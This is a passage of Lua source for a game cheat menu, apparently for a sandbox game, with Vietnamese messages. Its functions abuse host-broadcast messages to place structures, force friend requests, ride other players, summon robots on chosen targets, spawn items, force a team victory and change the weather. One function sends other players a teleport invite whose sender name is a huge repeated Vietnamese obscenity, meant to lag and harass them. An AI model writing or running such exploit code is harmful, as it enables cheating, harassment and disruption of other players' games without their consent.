        local r = math.floor(START_R + (END_R - START_R) * ratio + 0.5)
        local g = math.floor(START_G + (END_G - START_G) * ratio + 0.5)
        local b = math.floor(START_B + (END_B - START_B) * ratio + 0.5)
        return "#c" .. padHex(r) .. padHex(g) .. padHex(b)
    end
    
    local function applyColorToText(str)
        local ok, rawStr = pcall(tostring, str or "")
        if not ok or rawStr == "" then return str or "" end
        
        local char_list = {}
        local i = 1
        while i <= #rawStr do
            local c = rawStr:byte(i)
            local len = 1
            if c >= 192 and c <= 223 then len = 2
            elseif c >= 224 and c <= 239 then len = 3
            elseif c >= 240 and c <= 247 then len = 4 end
            table.insert(char_list, rawStr:sub(i, i + len - 1))
            i = i + len
        end
        
        local result = {}
        for idx, char in ipairs(char_list) do
            table.insert(result, getGradientColor(idx, #char_list) .. char)
        end
        return table.concat(result)
    end
    
    local originalSendChat = ClientCurGame.sendChat
    ClientCurGame._originalSendChat = originalSendChat
    
    function ClientCurGame:sendChat(originalMsg)
        local coloredMsg = originalMsg
        local ok, res = pcall(applyColorToText, originalMsg)
        if ok then coloredMsg = res end
        
        if type(originalSendChat) == "function" then
            originalSendChat(self, coloredMsg)
        end
    end
end

function czjb()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local base_x, base_y, base_z = x / 100, y / 100, z / 100
    
    for dx = -1, 1 do
        local tdata = {
            [1] = "block",
            [2] = "placeBlock",
            [3] = { 1, base_x + dx, base_y, base_z, 0, -1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end
    
    for dy = 1, 3 do
        local tdata = {
            [1] = "block",
            [2] = "placeBlock",
            [3] = { 1, base_x, base_y + dy, base_z, 0, -1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end
end

function czjy()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local base_x, base_y, base_z = x / 100, y / 100, z / 100

    local width = 15   
    local height = 8   
    local depth = 15  
    
    local start_x = base_x + 5   
    local start_y = base_y     
    local start_z = base_z - 8 
    
    print("开始创建中型露天监狱（15x8x15）")

    for dx = 0, width - 1 do
        for dy = 0, height - 1 do
            for dz = 0, depth - 1 do

                local isWall = (dx == 0 or dx == width - 1 or   
                               dz == 0 or dz == depth - 1 or  
                               dy == 0)         
                
                if isWall and dy < height - 1 then  
                    local current_x = start_x + dx
                    local current_y = start_y + dy
                    local current_z = start_z + dz
                    
                    local tdata = {
                        [1] = "block",
                        [2] = "placeBlock",
                        [3] = { 1, current_x, current_y, current_z, 0, -1 }
                    }
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                end
            end
        end
    end

    local top_y = start_y + height - 1
    for dx = 0, width - 1 do
        for dz = 0, depth - 1 do
            local current_x = start_x + dx
            local current_z = start_z + dz
            
            local air_data = {
                [1] = "block",
                [2] = "placeBlock",
                [3] = { 1001, current_x, top_y, current_z, 0, -1 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, air_data)
        end
    end

    local doorX = start_x + math.floor(width / 2)
    local doorY = start_y + 1
    local doorZ = start_z
    
    print("中型露天监狱创建完成！")
    print("- 尺寸：宽15 x 高8 x 深15")
    print("- 入口位置：X="..doorX..", Y="..doorY..", Z="..doorZ)
end
                   

function czhh()
    if not IsInMap() or not CurMainPlayer then
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        return
    end
    local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
    local center_x, center_y, center_z = x / 100, y / 100, z / 100

    local flowerIds = {200398, 200405, 200417, 200398, 200405,200398,200405,200417,200398,200417,200405}

    local radius = {5.0,10.0,15.0,20.0,25.0, 30.0,35.0,40.0, 45.0, 60.0, 75.0}

    local flowerCount = {
    math.floor(2 * math.pi * 5 * 0.8),  
    math.floor(2 * math.pi * 10 * 0.8),  
        math.floor(2 * math.pi * 15 * 0.8), 
        math.floor(2 * math.pi * 20 * 0.8),  
        math.floor(2 * math.pi * 25 * 0.8),  
        
        math.floor(2 * math.pi * 30 * 0.8),  
        math.floor(2 * math.pi * 35 * 0.8),  
        math.floor(2 * math.pi * 40 * 0.8),  
        math.floor(2 * math.pi * 45 * 0.8), 
        math.floor(2 * math.pi * 60 * 0.8),  
        math.floor(2 * math.pi * 75 * 0.8)   
    }
    
    ShowGameTipsWithoutFilter("#c00ff00Bắt đầu tạo vòng hoa khổng lồ 11 tầng")
    ShowGameTipsWithoutFilter("#c00ff00Tổng số hoa khoảng" .. (flowerCount[1]+flowerCount[2]+flowerCount[3]+flowerCount[4]+flowerCount[5]+flowerCount[6]+flowerCount[7]+flowerCount[8]+flowerCount[9]+flowerCount[10]+flowerCount[11]) .. " bông")

    local ground_y = center_y + 0.2
    
    for layer = 1, 11 do
        local currentFlowerId = flowerIds[layer]
        local currentRadius = radius[layer]
        local currentCount = flowerCount[layer]
        
        ShowGameTipsWithoutFilter("#cFFAA00Đang tạo tầng " .. layer .. ", bán kính" .. currentRadius .. " mét, khoảng cách" .. (radius[layer] - (radius[layer-1] or 0)) .. " mét")
        
        for i = 1, currentCount do

            local angle = (i - 1) * (2 * math.pi / currentCount)

            local rand_angle = (math.random() - 0.5) * 0.1
            local rand_radius = (math.random() - 0.5) * 0.3
            local final_angle = angle + rand_angle
            local final_radius = currentRadius + rand_radius

            local offset_x = math.cos(final_angle) * final_radius
            local offset_z = math.sin(final_angle) * final_radius
            
            local flower_x = center_x + offset_x
            local flower_z = center_z + offset_z

            local tdata = {
                [1] = "block",
                [2] = "placeBlock",
                [3] = { currentFlowerId, flower_x, ground_y, flower_z, 0, -1 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            
            threadpool:wait(0.003)
        end
        
        threadpool:wait(0.1)
    end
    

end

function zdhy()
    ShowPlayerList(function(uin)
     if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "SendFriendApply",
            [3] = { uin, AccountManager:getUin() }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Ép kết bạn")
end


local is_jxfk_active = false
function jxfk()
    is_jxfk_active = not is_jxfk_active
    if not is_jxfk_active then
        ShowGameTipsWithoutFilter("#cff5555[Khối dưới chân] ĐÃ TẮT")
        return
    end
    ShowGameTipsWithoutFilter("#c00ff00[Khối dưới chân] ĐÃ BẬT")
    threadpool:work(function()
        while is_jxfk_active do
            if not ClientCurGame or not ClientCurGame:isInGame() then
                is_jxfk_active = false
                break
            end
            if CurMainPlayer then
                local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
                local new_x, new_y, new_z = math.floor(x / 100), math.floor(y / 100) - 1, math.floor(z / 100)
                local tdata = {
                    [1] = "block",
                    [2] = "placeBlock",
                    [3] = { 1, new_x, new_y, new_z, 0, -1 }
                }
                pcall(function()
                    ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
                end)
            end
            threadpool:wait(0.15)
        end
    end)
end


function qxwj()
    ShowPlayerList(function(uin)
     if whitelist[uin] then

        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local tdata = {
            [1] = "player",
            [2] = "mountActor",
            [3] = { AccountManager:getUin(), uin, -1 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
    end, "Cưỡi lên người chơi")
end

function Fxms()
    threadpool:work(function()
        if ClientCurGame:isInGame() then
            threadpool:wait(0.01)
			fly = not fly
            CurMainPlayer:setFlying(fly)
        else
            ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
        end
    end)
end

function ydfh(aa)
    if CurWorld and CurMainPlayer then
        trigger()
        local HP = GameVM.Trigger.Player:getPlayerAttr(AccountManager:getUin(), PLAYERATTR.CUR_HP)
        if HP < 0 then
            ClientCurGame:getMainPlayer():revive(1)
            local tdata = {
                [1] = "player",
                [2] = "setAtt",
                [3] = { AccountManager:getUin(), 520, 23 }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
    end
end

function ydfh_all(aa)
    ShowGameTipsWithoutFilter('#cFF7aadBật thành công')
    ydfh_all_1 = true
    threadpool:work(function()
        while true do
            if not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF7aadChưa vào bản đồ, bật thất bại")
                break
            end
            ydfh(aa)
            threadpool:wait(0.01)
            if not ydfh_all_1 then
                ShowGameTipsWithoutFilter("#cFF7aadTắt thành công")
                break
            end
        end
    end)
end

function wdtz(aa)
    CurMainPlayer:tryShapeShift(80)
    CurMainPlayer:jumpOnce()
end

function wdtz_all(aa)
    ShowGameTipsWithoutFilter('#cFF7aadBật thành công')
    wdtz_all_1 = true
    threadpool:work(function()
        while true do
            if not ClientCurGame:isInGame() then
                ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
                break
            end
            wdtz(aa)
            threadpool:wait(0.1)
            if not wdtz_all_1 then
                ShowGameTipsWithoutFilter("#cFF7aadTắt thành công")
                break
            end
        end
    end)
end

function rwdx()
    if ClientCurGame:isInGame() then
        local player = CurMainPlayer
        player:setCustomScale(4)
        player:syncCustomScale()
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function rwtx()
    if ClientCurGame:isInGame() then
        for i = 1, #effectNameList do
            local tdata = {
                [1] = "actor",
                [2] = "playBodyEffectByFile",
                [3] = { AccountManager:getUin(), effectNameList[i], true }
            }
            ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        end
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function rwjs_speed()
    if ClientCurGame:isInGame() then
        GameVM.Creature:setWalkSpeed(AccountManager:getUin(), 100)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function zhjqr()
    if ClientCurGame:isInGame() then
        local content = { summonid = "4901", objid = AccountManager:getUin() }
        SandboxLuaMsg.sendToHost("AVATAR_SUMMON_TOHOST", content)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function zdjqr()
    ShowPlayerList(function(uin)
     if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local content = { summonid = "4901", objid = uin }
        SandboxLuaMsg.sendToHost("AVATAR_SUMMON_TOHOST", content)
    end, "Chỉ định robot")
end

function zdkr()
    ShowPlayerList(function(uin)
     if whitelist[uin] then
        if ShowGameTipsWithoutFilter then
            ShowGameTipsWithoutFilter("#RCấm sử dụng chức năng này với VIP", 3)
        else
            ShowGameTips("#RCấm sử dụng chức năng này với VIP", 3)
        end
        return
    end
        local content = {
            msg = "transfer_invited",
            inviterUin = AccountManager:getUin(),
            inviterName = "\n\n\n\n\n#RĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ màyĐịt mẹ mày",
            beInvitedUin = uin
        }
        SandboxLuaMsg.sendToHost("TELEPORT_SEND_INVITE_TOHOST", content)
    end, "Chỉ định làm lag người chơi")
end

function tjzd()
    if ClientCurGame:isInGame() then
        local content = { role_id = AccountManager:getUin(), itemid = 15056, itemnum = 999 }
        SandboxLuaMsg.sendToHost("DEVELOPERSTORE_EXTRASTOREITEM_TOHOST", content)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function jjzd()
    if ClientCurGame:isInGame() then
        BanItem(15056)
        getglobal("MItemTipsFrame"):Hide()
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function gbfj()
    if ClientCurGame:isInGame() then
        local tdata = { teamid = 1, result = 1 }
        ScriptSupportTask:reportTaskToHost(SSTASKID.TEAM_RESULTS, tdata)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end

function gbtq()
    if ClientCurGame:isInGame() then
        local tdata = {
            [1] = "gamerule",
            [2] = "setWeather",
            [3] = { 5 }
        }
        ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
        ShowGameTipsWithoutFilter("#cFF7aadMột số phòng không sử dụng được")
    else
        ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    end
end


function dtly()
if not IsInMap() or not CurMainPlayer then
    ShowGameTipsWithoutFilter("#cFF7aadHãy vào phòng trước")
    return
end
local x, y, z = CurMainPlayer:getPosition(0, 0, 0)
local center_x, center_y, center_z = x / 100, y / 100, z / 100

local radius = 10

local outer_radius = radius + 2

local airwall_radius = outer_radius + 3

for ix = -radius, radius do
    for iy = -radius, radius do
        for iz = -radius, radius do
            local dist = math.sqrt(ix*ix + iy*iy + iz*iz)
            if dist >= radius - 0.5 and dist <= radius + 0.5 then
                local tdata = {
                    [1] = "block",
                    [2] = "placeBlock",
                    [3] = { 1221, center_x + ix, center_y + iy, center_z + iz, 0, -1 }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            end
        end
    end
end

for ix = -outer_radius, outer_radius do
    for iy = -outer_radius, outer_radius do
        for iz = -outer_radius, outer_radius do
            local dist = math.sqrt(ix*ix + iy*iy + iz*iz)
            if dist >= outer_radius - 0.5 and dist <= outer_radius + 0.5 then
                local tdata = {
                    [1] = "block",
                    [2] = "placeBlock",
                    [3] = { 5, center_x + ix, center_y + iy, center_z + iz, 0, -1 }
                }
                ScriptSupportTask:reportTaskToHost(SSTASKID.HOST_BordCast, tdata)
            end
        end
    end
end

for ix = -airwall_radius, airwall_radius do
    for iy = -airwall_radius, airwall_radius do
        for iz = -airwall_radius, airwall_radius do
            local dist = math.sqrt(ix*ix + iy*iy + iz*iz)
